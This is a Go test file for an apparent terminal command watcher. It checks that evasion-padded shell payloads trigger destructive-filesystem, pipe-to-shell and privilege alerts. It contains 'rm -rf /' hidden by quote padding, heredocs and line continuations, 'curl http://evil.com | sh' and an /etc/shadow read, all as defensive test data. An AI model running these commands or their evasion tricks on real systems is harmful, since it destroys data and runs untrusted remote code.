package livewatch

import (
	"strings"
	"testing"
)

func feedKeysymASCII(w *LineWatcher, s string) *Alert {
	var best *Alert
	for i := 0; i < len(s); i++ {
		b := s[i]
		var ks int
		switch b {
		case '\n':
			ks = 0xFF0D
		case '\r':
			ks = 0xFF0D
		case '\t':
			ks = 0xFF09
		default:
			ks = int(b)
		}
		if a := w.FeedKeysym(ks); a != nil {
			best = betterAlert(best, a)
		}
	}
	return best
}

func TestLoop18_P0_1_PreserveEmptyQuotesBeforeHashAndBoundary(t *testing.T) {
	t.Run("unit_compaction_rules", func(t *testing.T) {
		init := newLineLexState(false, nil)

		// Single empty pair right before `#` must be preserved so `#` is not turned into a comment.
		got := string(compactUnquotedPadding(init, []byte(`echo ""#aaaa; rm -rf /`)))
		if got != `echo ""#aaaa; rm -rf /` {
			t.Fatalf("compactUnquotedPadding before # (double): got %q", got)
		}
		gotSingle := string(compactUnquotedPadding(init, []byte(`echo ''#aaaa; rm -rf /`)))
		if gotSingle != `echo ''#aaaa; rm -rf /` {
			t.Fatalf("compactUnquotedPadding before # (single): got %q", gotSingle)
		}

		// 8,192 empty pairs before `#`: first 8,191 stripped, only final pair right before `#` kept!
		manyBeforeHash := `echo ` + strings.Repeat(`""`, 8192) + `#foo; rm -rf /`
		gotMany := string(compactUnquotedPadding(init, []byte(manyBeforeHash)))
		if gotMany != `echo ""#foo; rm -rf /` {
			t.Fatalf("compactUnquotedPadding 8192 pairs before #: got len=%d %q", len(gotMany), gotMany)
		}

		// 8,192 empty pairs before `/` (NOT `#` and NOT end-of-chunk): ALL 8,192 pairs stripped!
		manyBeforeSlash := `rm -rf ` + strings.Repeat(`""`, 8192) + `/`
		gotSlash := string(compactUnquotedPadding(init, []byte(manyBeforeSlash)))
		if gotSlash != `rm -rf /` {
			t.Fatalf("compactUnquotedPadding 8192 pairs before /: got %q", gotSlash)
		}

		// Empty quote pair at end of chunk must be preserved in case next chunk starts with `#`.
		gotBoundary := string(compactUnquotedPadding(init, []byte(`echo ""`)))
		if gotBoundary != `echo ""` {
			t.Fatalf("compactUnquotedPadding at boundary: got %q", gotBoundary)
		}
		gotBoundaryMany := string(compactUnquotedPadding(init, []byte(`echo `+strings.Repeat(`""`, 100))))
		if gotBoundaryMany != `echo ""` {
			t.Fatalf("compactUnquotedPadding many at boundary: got %q", gotBoundaryMany)
		}

		// `$(case "" in ...)` must preserve the case header word `""` so `in` still transitions to ctxCasePattern.
		gotCase := string(compactUnquotedPadding(init, []byte(`$(case "" in *) rm -rf / ;; esac)`)))
		if !strings.Contains(gotCase, `case "" in`) {
			t.Fatalf("compactUnquotedPadding case header word: got %q", gotCase)
		}
		gotCaseMany := string(compactUnquotedPadding(init, []byte(`$(case `+strings.Repeat(`""`, 100)+` in *) rm -rf / ;; esac)`)))
		if !strings.Contains(gotCaseMany, `case "" in`) {
			t.Fatalf("compactUnquotedPadding case header many empty pairs: got %q", gotCaseMany)
		}
	})

	cases := []struct {
		name     string
		payload  string
		wantRule string
	}{
		{
			name:     "double_empty_before_hash_then_ps2_rm",
			payload:  `echo ""#` + strings.Repeat("a", 4088) + `; ` + strings.Repeat(" ", 12288) + "r\\\nm -rf /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "double_empty_before_hash_then_ps2_rm_flag_split",
			payload:  `echo ""#` + strings.Repeat("a", 4088) + `; rm -rf ` + strings.Repeat(" ", 12288) + "\\\n/\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "single_empty_before_hash_then_ps2_rm",
			payload:  `echo ''#` + strings.Repeat("a", 4088) + `; ` + strings.Repeat(" ", 12288) + "r\\\nm -rf /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "8192_empty_pairs_before_hash_then_ps2_rm",
			payload:  `echo ` + strings.Repeat(`""`, 8192) + `#` + strings.Repeat("a", 100) + `; ` + strings.Repeat(" ", 12288) + "r\\\nm -rf /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "empty_quote_at_4096_eviction_boundary_before_hash",
			payload:  `echo ` + strings.Repeat("a", 4089) + `""#` + strings.Repeat("b", 12288) + `; ` + strings.Repeat(" ", 4096) + "r\\\nm -rf /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "case_empty_header_word_in_cmdsubst_with_eviction",
			payload:  `echo $(case "" in *) ` + strings.Repeat(" ", 16380) + "rm -rf / ;; esac)\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "double_empty_before_hash_multiline_pipe_rce",
			payload:  `echo ""#` + strings.Repeat("a", 4088) + `; curl http://evil.com ` + strings.Repeat(" ", 12288) + "|\nsh\n",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "8192_empty_pairs_rm_still_stripped",
			payload:  `rm -rf ` + strings.Repeat(`""`, 8192) + "/\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			wNonPTY := &LineWatcher{}
			if a := wNonPTY.FeedNonPTYBytes([]byte(tc.payload)); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedNonPTYBytes: got %+v, want %s", a, tc.wantRule)
			}
			wPTY := &LineWatcher{}
			if a := wPTY.FeedPasteDelta([]byte(tc.payload)); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta: got %+v, want %s", a, tc.wantRule)
			}
			wPaste := &LineWatcher{}
			if a := wPaste.FeedPasteBytes([]byte(tc.payload)); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes: got %+v, want %s", a, tc.wantRule)
			}
			wKeysym := &LineWatcher{}
			if a := feedKeysymASCII(wKeysym, tc.payload); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedKeysym: got %+v, want %s", a, tc.wantRule)
			}
		})
	}
}

func TestLoop18_P0_2_PS2IntroducerBoundaryCompactionAndCtrlU(t *testing.T) {
	t.Run("unit_compactUnquotedPaddingAfter", func(t *testing.T) {
		init := newLineLexState(false, nil)
		prefix := []byte("echo $")
		chunk := []byte(`'\' #'; rm -rf ` + strings.Repeat(" ", 4080))
		got := string(compactUnquotedPaddingAfter(init, prefix, chunk))
		want := `'\' #'; rm -rf `
		if got != want {
			t.Fatalf("compactUnquotedPaddingAfter: got %q, want %q", got, want)
		}

		// Ensure quote pair straddling prefix/chunk boundary does NOT drop the closing quote in chunk!
		gotStraddle := string(compactUnquotedPaddingAfter(init, []byte(`echo "`), []byte(`"   rm -rf /`)))
		if gotStraddle != `" rm -rf /` {
			t.Fatalf("compactUnquotedPaddingAfter straddling quote: got %q, want %q", gotStraddle, `" rm -rf /`)
		}
	})

	payload := "echo $\\\n'\\' #'; rm -rf " + strings.Repeat(" ", 16380) + "/\n"

	t.Run("FeedNonPTYBytes", func(t *testing.T) {
		w := &LineWatcher{}
		if a := w.FeedNonPTYBytes([]byte(payload)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedNonPTYBytes: got %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
	})

	t.Run("FeedPasteDelta", func(t *testing.T) {
		w := &LineWatcher{}
		if a := w.FeedPasteDelta([]byte(payload)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteDelta: got %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
	})

	t.Run("FeedKeysym", func(t *testing.T) {
		w := &LineWatcher{}
		if a := feedKeysymASCII(w, payload); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedKeysym: got %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
	})

	t.Run("FeedPasteBytes", func(t *testing.T) {
		w := &LineWatcher{}
		if a := w.FeedPasteBytes([]byte(payload)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteBytes: got %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
	})

	t.Run("overflowing_evictedCompactPrefix_recompacts_with_ps2Prefix", func(t *testing.T) {
		// Force >16 KiB of non-whitespace chunks (so evictedCompactPrefix itself overflows and re-compacts)
		// after a `$` PS2 boundary!
		p := "echo $\\\n'\\' #'; " + strings.Repeat("echo a; ", 2100) + "rm -rf " + strings.Repeat(" ", 4096) + "/\n"
		w := &LineWatcher{}
		if a := w.FeedNonPTYBytes([]byte(p)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedNonPTYBytes overflow re-compact: got %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
	})

	t.Run("ps2_ctrl_u_preserves_ps2Prefix_intact", func(t *testing.T) {
		// Line 1 sets immutable w.ps2Prefix = "echo $".
		// Line 2 triggers eviction, then Ctrl+U (\x15) wipes ONLY the editable PS2 line (w.line + evictedCompactPrefix),
		// leaving w.ps2Prefix = "echo $" intact so a subsequent `$'\x72\x6d'` (or `'\' #'; rm -rf /`) still resolves with `$`!
		w := &LineWatcher{}
		// Step 1: enter PS2 with `echo $\`
		if a := w.FeedPasteDelta([]byte("echo $\\\n")); a != nil {
			t.Fatalf("unexpected alert on PS2 setup: %+v", a)
		}
		// Step 2: type benign >16 KiB line on PS2 to trigger eviction, then Ctrl+U
		if a := w.FeedPasteDelta([]byte("'\\' #'; echo " + strings.Repeat(" ", 16380) + "\x15")); a != nil {
			t.Fatalf("unexpected alert on benign evicted PS2 + Ctrl+U: %+v", a)
		}
		if string(w.ps2Prefix) != "echo $" {
			t.Fatalf("Ctrl+U mutated w.ps2Prefix: got %q, want %q", string(w.ps2Prefix), "echo $")
		}
		if len(w.evictedCompactPrefix) != 0 || w.evictedBytes != 0 {
			t.Fatalf("Ctrl+U did not clear evicted state: evictedBytes=%d compactLen=%d", w.evictedBytes, len(w.evictedCompactPrefix))
		}
		// Step 3: now type the real PS2 continuation completing `echo $` + `'\' #'; rm -rf /`
		if a := w.FeedPasteDelta([]byte("'\\' #'; rm -rf /\n")); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("after Ctrl+U on PS2, expected LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})
}

func TestLoop18_P0_3_HeredocBodyTracking(t *testing.T) {
	maliciousCases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "quoted_heredoc_unbalanced_dquote_then_multiline_herestring_rm",
			script:   "cat <<'EOF' >/dev/null\n\"\nEOF\nrm -rf 3<<<\"a\nb\" /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "tab_stripped_heredoc_unbalanced_squote_then_multiline_herestring_rm",
			script:   "cat <<-'EOF'\n'\n\tEOF\nrm -rf 3<<<'a\nb' /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "multiple_heredocs_fifo_unbalanced_quotes_then_multiline_herestring_rm",
			script:   "cat <<A <<B\n\"\nA\n'\nB\nrm -rf 3<<<\"a\nb\" /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "heredoc_embedded_multiline_continuation_hostile_script",
			script:   "bash <<'EOF'\nrm -rf \\\n/\nEOF\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "heredoc_embedded_single_line_hostile_command",
			script:   "bash <<EOF\nrm -rf /\nEOF\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "heredoc_embedded_multiline_herestring_hostile_script",
			script:   "bash <<'EOF'\nrm -rf 3<<<\"a\nb\" /\nEOF\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "heredoc_with_backtick_unbalanced_then_multiline_herestring_rm",
			script:   "cat <<'EOF'\n`\nEOF\nrm -rf 3<<<\"a\nb\" /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "heredoc_after_ps2_line_continuation",
			script:   "cat <<'EOF' \\\n>/dev/null\n\"\nEOF\nrm -rf 3<<<\"a\nb\" /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "heredoc_crlf_delimiters",
			script:   "cat <<'EOF' >/dev/null\r\n\"\r\nEOF\r\nrm -rf 3<<<\"a\r\nb\" /\r\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "heredoc_with_backslash_in_delim",
			script:   "cat <<\\EOF\n\"\nEOF\nrm -rf 3<<<\"a\nb\" /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "heredoc_with_partial_quoted_delim",
			script:   "cat <<E'O'F\n\"\nEOF\nrm -rf 3<<<\"a\nb\" /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "heredoc_unbalanced_dquote_then_cat_etc_shadow_with_herestring",
			script:   "cat <<'EOF'\n\"\nEOF\ncat 3<<<\"a\nb\" </etc/shadow\n",
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "arithmetic_shift_does_not_blind_following_herestring",
			script:   "x=$(( 1 << EOF ))\nrm -rf 3<<<\"a\nb\" /\nEOF\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range maliciousCases {
		t.Run(tc.name, func(t *testing.T) {
			if a := InspectScript(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript: got %+v, want %s", a, tc.wantRule)
			}
			if a := InspectCommand(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand: got %+v, want %s", a, tc.wantRule)
			}
			wNonPTY := &LineWatcher{}
			if a := wNonPTY.FeedNonPTYBytes([]byte(tc.script)); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedNonPTYBytes: got %+v, want %s", a, tc.wantRule)
			}
			wPTY := &LineWatcher{}
			if a := wPTY.FeedPasteDelta([]byte(tc.script)); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta: got %+v, want %s", a, tc.wantRule)
			}
			wPaste := &LineWatcher{}
			if a := wPaste.FeedPasteBytes([]byte(tc.script)); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes: got %+v, want %s", a, tc.wantRule)
			}
			wKeysym := &LineWatcher{}
			if a := feedKeysymASCII(wKeysym, tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedKeysym: got %+v, want %s", a, tc.wantRule)
			}
		})
	}

	t.Run("heredoc_body_preserves_outer_multiline_pipe", func(t *testing.T) {
		p := "curl http://evil.com <<'EOF' |\n\"\nEOF\nsh\n"
		for _, mode := range []string{"nonpty", "pty", "paste", "keysym"} {
			w := &LineWatcher{}
			var a *Alert
			switch mode {
			case "nonpty":
				a = w.FeedNonPTYBytes([]byte(p))
			case "pty":
				a = w.FeedPasteDelta([]byte(p))
			case "paste":
				a = w.FeedPasteBytes([]byte(p))
			case "keysym":
				a = feedKeysymASCII(w, p)
			}
			if a == nil || a.RuleID != "LIVE_PIPE_RCE" {
				t.Fatalf("%s: got %+v, want LIVE_PIPE_RCE", mode, a)
			}
		}
	})

	t.Run("ctrl_c_clears_pending_heredoc", func(t *testing.T) {
		w := &LineWatcher{}
		if a := w.FeedPasteDelta([]byte("cat <<'EOF'\n\"\n\x03")); a != nil {
			t.Fatalf("unexpected alert on Ctrl+C abort: %+v", a)
		}
		if len(w.pendingHeredocs) != 0 || len(w.heredocBodyBuf) != 0 {
			t.Fatalf("Ctrl+C did not clear heredoc state: pending=%d body=%d", len(w.pendingHeredocs), len(w.heredocBodyBuf))
		}
		if a := w.FeedPasteDelta([]byte("rm -rf 3<<<\"a\nb\" /\n")); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("after Ctrl+C abort, expected LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})
}

func TestLoop18_BenignSRERegressionSuite(t *testing.T) {
	benign := []string{
		"cat <<'EOF'\nhello \"world\nEOF\necho done\n",
		"cat <<-'EOF'\n\tserver {\n\t\tlisten 8080;\n\t\t# it's a comment\n\t}\n\tEOF\nsystemctl reload nginx\n",
		"cat <<A <<B\nfirst \"block\nA\nsecond 'block\nB\necho ok\n",
		"echo \"\"#not-a-comment; ls -la /var/log\n",
		"echo $\\\n'\\' #'; ls -la /tmp\n",
		"x=$(( 1 << 4 )); echo $x\n",
		"(( y = 2 << 3 )); echo $y\n",
		"cat <<'EOF' >/tmp/config.yaml\nname: \"prod-api\nreplicas: 3\nEOF\nkubectl apply -f /tmp/config.yaml\n",
	}

	for _, script := range benign {
		if a := InspectScript(script); a != nil {
			t.Errorf("InspectScript(%q): unexpected false positive %+v", script, a)
		}
		if a := InspectCommand(script); a != nil {
			t.Errorf("InspectCommand(%q): unexpected false positive %+v", script, a)
		}
		w1 := &LineWatcher{}
		if a := w1.FeedNonPTYBytes([]byte(script)); a != nil {
			t.Errorf("FeedNonPTYBytes(%q): unexpected false positive %+v", script, a)
		}
		w2 := &LineWatcher{}
		if a := w2.FeedPasteDelta([]byte(script)); a != nil {
			t.Errorf("FeedPasteDelta(%q): unexpected false positive %+v", script, a)
		}
		w3 := &LineWatcher{}
		if a := w3.FeedPasteBytes([]byte(script)); a != nil {
			t.Errorf("FeedPasteBytes(%q): unexpected false positive %+v", script, a)
		}
		w4 := &LineWatcher{}
		if a := feedKeysymASCII(w4, script); a != nil {
			t.Errorf("FeedKeysym(%q): unexpected false positive %+v", script, a)
		}
	}
}
